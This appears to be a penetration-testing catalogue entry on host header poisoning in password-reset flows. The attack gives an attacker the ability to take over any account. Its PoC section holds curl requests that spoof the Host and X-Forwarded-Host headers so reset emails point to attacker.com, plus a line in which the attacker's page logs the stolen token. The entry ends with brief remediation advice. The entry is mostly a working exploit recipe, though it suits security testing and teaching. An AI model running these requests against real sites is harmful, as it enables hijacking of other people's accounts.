---
title: Host Header Poisoning (Password Reset Link Hijack → Arbitrary Account Takeover)
cve: None (implementation flaw)
severity: critical
cvss: 9.1
product: In-house password recovery/invitation links (URL built from Host header)
versions: Any
ports: 80, 443
keywords: host, header, poisoning, password reset, link, hijack
entry: Host / X-Forwarded-Host of POST /api/user/findpwd
verified: false
sources: Compiled from public materials (implementation flaw category)
---

## Fingerprinting

- The URL in password recovery/invitation/payment callback emails matches the request Host;
- A reverse proxy is present and the application reads `X-Forwarded-Host`.

## Prerequisites

- Links in emails/SMS are built server-side from the Host header; the attacker can trigger sending.

## PoC

```bash
# 1) Change Host to trigger reset, check the link domain in the email
curl -s -X POST 'https://target/api/user/findpwd' \
  -H 'Host: attacker.com' -H 'Content-Type: application/json' \
  -d '{"email":"victim@corp.com"}'

# 2) Use XFH in reverse proxy scenarios
curl -s -X POST 'https://target/api/user/findpwd' \
  -H 'X-Forwarded-Host: attacker.com' -d '{"email":"victim@corp.com"}'
# Verdict: if the link in the received email is https://attacker.com/reset?token=... = hit

# 3) Dual Host / absolute URI variants
curl -s 'https://target/api/user/findpwd' -H 'Host: attacker.com:443'
```

```bash
# 4) Use the hijacked token to change the password (requires the victim to click the link, or verify the chain with your own account)
curl -s 'https://attacker.com/reset?token=<token>'   # Landing page logs the token
```

## Exploitation Steps

1. First verify the chain with your own account (receive your own email);
2. Change Host/XFH and send again, compare the domain in the email;
3. A hit means "can hijack any user's reset link";
4. Evidence: comparison of the two requests and the links in the two emails (token redacted).

## Remediation and Mitigation

- Site URLs should come from a configuration whitelist, not the request Host; validate Host against allowed values; bind reset tokens to the user.

## References

- OWASP Host Header attacks; CWE-644.
